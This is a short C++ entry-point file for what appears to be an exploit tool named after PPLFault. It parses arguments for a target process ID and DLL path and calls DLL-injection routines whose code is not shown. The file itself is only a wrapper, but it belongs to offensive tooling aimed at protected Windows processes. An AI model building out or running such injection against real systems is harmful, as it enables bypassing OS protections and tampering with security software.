#include "exploit.h"
#include "PPLFault.h"

#include <iostream>

//#define VERSION1

BOOL g_bVerbose = FALSE;
BOOL g_bDebug = FALSE;
BOOL g_bForce = FALSE;
DWORD g_dwProcessId = 0;
LPWSTR g_pwszDllPath = NULL;
LPWSTR g_pwszProcessName = NULL;
LPWSTR g_pwszLogPipe = NULL;

int wmain(int argc, wchar_t* argv[])
{
    if (!ParseArguments(argc, argv))
        return 1;

    PrintArguments();

#ifdef VERSION1
    return InjectDllv1(g_dwProcessId, g_pwszDllPath) ? 0 : 1;
#else
    return InjectDllv2(g_dwProcessId, g_pwszDllPath);
#endif
}
